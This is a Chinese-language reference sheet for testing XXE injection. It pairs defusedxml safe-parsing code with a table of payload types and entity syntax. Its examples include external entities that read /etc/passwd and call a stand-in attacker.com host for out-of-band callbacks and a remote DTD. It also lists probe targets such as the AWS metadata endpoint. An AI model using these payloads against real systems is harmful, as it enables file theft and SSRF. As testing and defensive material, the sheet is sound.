# API 参考：测试 XXE 注入漏洞

## defusedxml 库（安全解析）

### 安装
```bash
pip install defusedxml
```

### 安全解析
```python
import defusedxml.ElementTree as ET
# 阻断外部实体、DTD 处理和实体扩展
tree = ET.fromstring(xml_string)
```

默认启用的防护：
- `forbid_dtd`：阻断 DOCTYPE 声明
- `forbid_entities`：阻断实体定义
- `forbid_external`：阻断 SYSTEM/PUBLIC 实体

## requests 库（XXE 测试）

### 发送 XML Payload
```python
headers = {"Content-Type": "application/xml"}
resp = requests.post(url, headers=headers, data=xxe_payload)
```

## XXE Payload 类型
| 类型 | 描述 | 检测方式 |
|------|------|---------|
| 经典型（带内） | 实体值出现在响应中 | 检查文件内容 |
| 盲型（OOB HTTP） | 实体触发 HTTP 回调 | 监控回调服务器 |
| 盲型（OOB DNS） | 实体触发 DNS 查询 | 监控 DNS 服务器 |
| 参数实体 | 在 DTD 中使用 `%entity;` | 检查回调服务器 |
| PHP filter | 对文件内容进行 base64 编码 | 解码响应中的 base64 |
| 通过 XXE 的 SSRF | 访问内部 URL | 检查是否有元数据/内部数据 |

## XXE 实体语法
```xml
<!-- 内部实体 -->
<!ENTITY name "value">

<!-- 外部实体（文件读取） -->
<!ENTITY xxe SYSTEM "file:///etc/passwd">

<!-- 外部实体（HTTP） -->
<!ENTITY xxe SYSTEM "http://attacker.com/callback">

<!-- 参数实体（在 DTD 中使用） -->
<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
%xxe;
```

## 测试用文件路径
| 操作系统 | 文件 | 内容指示符 |
|---------|------|-----------|
| Linux | `/etc/passwd` | `root:x:0:0` |
| Linux | `/etc/hostname` | 主机名字符串 |
| Windows | `c:/windows/win.ini` | `[fonts]` |
| AWS | `http://169.254.169.254/latest/meta-data/` | `ami-id` |

## 参考资料
- defusedxml: https://github.com/tiran/defusedxml
- OWASP XXE 预防: https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
- PortSwigger XXE: https://portswigger.net/web-security/xxe
- PayloadsAllTheThings XXE: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection
